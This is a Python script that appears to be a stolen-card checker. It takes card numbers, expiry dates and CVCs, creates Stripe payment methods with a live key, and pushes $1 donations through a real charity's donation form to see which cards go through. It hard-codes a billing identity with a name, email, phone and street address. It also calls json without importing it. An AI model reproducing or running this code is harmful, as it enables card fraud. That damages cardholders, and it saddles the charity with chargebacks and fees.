import requests,re
import random
def Tele(ccx):
	ccx=ccx.strip()
	n = ccx.split("|")[0]
	mm = ccx.split("|")[1]
	yy = ccx.split("|")[2]
	cvc = ccx.split("|")[3]
	if "20" in yy:#Mo3gza
		yy = yy.split("20")[1]
	r = requests.session()
	
	random_amount1 = random.randint(1, 4)
	random_amount2 = random.randint(1, 99)

	headers = {
		'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
		'accept-language': 'en-US,en;q=0.9',
		'cache-control': 'max-age=0',
		'priority': 'u=0, i',
		'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Google Chrome";v="146"',
		'sec-ch-ua-mobile': '?0',
		'sec-ch-ua-platform': '"Windows"',
		'sec-fetch-dest': 'document',
		'sec-fetch-mode': 'navigate',
		'sec-fetch-site': 'none',
		'sec-fetch-user': '?1',
		'upgrade-insecure-requests': '1',
		'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
	}

	# Step 1: Get Form ID and Nonce
	response = requests.get('https://remember.org.au/campaigns/donate/', headers=headers)

	form_id = re.search(r'name="charitable_form_id" value="(.*?)"', response.text).group(1)
	donation_nonce = re.search(r'name="_charitable_donation_nonce" value="(.*?)"', response.text).group(1)

	# Step 2: Create Stripe Payment Method
	headers_stripe = {
		'accept': 'application/json',
		'accept-language': 'en-US,en;q=0.9',
		'content-type': 'application/x-www-form-urlencoded',
		'origin': 'https://js.stripe.com',
		'priority': 'u=1, i',
		'referer': 'https://js.stripe.com/',
		'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Google Chrome";v="146"',
		'sec-ch-ua-mobile': '?0',
		'sec-ch-ua-platform': '"Windows"',
		'sec-fetch-dest': 'empty',
		'sec-fetch-mode': 'cors',
		'sec-fetch-site': 'same-site',
		'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
	}

	data_stripe = f'type=card&card[number]={n}&card[cvc]={cvc}&card[exp_month]={mm}&card[exp_year]={yy}&payment_user_agent=stripe.js%2F6f8494a281%3B+stripe-js-v3%2F6f8494a281%3B+card-element&key=pk_live_51P0v83B09gpyA2Juu5SSq35nUSMyDWVutWv5RAWYv2XeUviqlqhfV5JlBgK64uhOVb0LWcthjR2aJwo5NkNfimZr00g4SiBFrz'
	response_stripe = requests.post('https://api.stripe.com/v1/payment_methods', headers=headers_stripe,
	                                data=data_stripe)

	pm = response_stripe.json()['id']

	# Step 3: Initial Donation Request
	headers_ajax = {
		'accept': 'application/json, text/javascript, */*; q=0.01',
		'accept-language': 'en-US,en;q=0.9',
		'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
		'origin': 'https://remember.org.au',
		'priority': 'u=1, i',
		'referer': 'https://remember.org.au/campaigns/donate/',
		'sec-ch-ua': '"Chromium";v="146", "Not-A.Brand";v="24", "Google Chrome";v="146"',
		'sec-ch-ua-mobile': '?0',
		'sec-ch-ua-platform': '"Windows"',
		'sec-fetch-dest': 'empty',
		'sec-fetch-mode': 'cors',
		'sec-fetch-site': 'same-origin',
		'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
		'x-requested-with': 'XMLHttpRequest',
	}

	data_ajax = {
		'charitable_form_id': f'{form_id}',
		f'{form_id}': '',
		'_charitable_donation_nonce': f'{donation_nonce}',
		'_wp_http_referer': '/campaigns/donate/',
		'campaign_id': '13890',
		'description': 'Donate',
		'ID': '429332',
		'gateway': 'stripe',
		'donation_amount': 'custom',
		'custom_donation_amount': '1.00',
		'title': '',
		'first_name': 'Soe',
		'last_name': 'Win',
		'email': 'leojinph69@gmail.com',
		'phone_type': '0',
		'phone': '3017750387',
		'address': '2912 Bluff Point Ln',
		'city': 'Silver Spring',
		'state': '0',
		'postcode': '20906',
		'country': 'US',
		'donation_reason': '',
		'stripe_payment_method': f'{pm}',
		'action': 'make_donation',
		'form_action': 'make_donation',
	}

	final_response = requests.post('https://remember.org.au/wp-admin/admin-ajax.php', headers=headers_ajax,
	                               data=data_ajax)

	try:
		res_json = final_response.json()
		scrt = res_json.get('secret') or res_json.get('client_secret')

		if scrt:
			pi_match = re.search(r"(pi_[^_]+)", scrt)
			pi = pi_match.group(1)

			headers_confirm = {
				'accept': 'application/json',
				'accept-language': 'en-US,en;q=0.9',
				'content-type': 'application/x-www-form-urlencoded',
				'origin': 'https://js.stripe.com',
				'referer': 'https://js.stripe.com/',
				'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36',
			}

			data_confirm = f'expected_payment_method_type=card&use_stripe_sdk=true&key=pk_live_51P0v83B09gpyA2Juu5SSq35nUSMyDWVutWv5RAWYv2XeUviqlqhfV5JlBgK64uhOVb0LWcthjR2aJwo5NkNfimZr00g4SiBFrz&client_attribution_metadata[client_session_id]=cf6d31ca-3ec7-4ee1-bc5c-6e45ed3bf9e0&client_attribution_metadata[merchant_integration_source]=l1&client_secret={scrt}'

			confirm_res = requests.post(f'https://api.stripe.com/v1/payment_intents/{pi}/confirm',
			                            headers=headers_confirm, data=data_confirm)
			return json.dumps(confirm_res.json(), indent=4)
		else:
			return json.dumps(res_json, indent=4)

	except Exception as e:
		return final_response.text
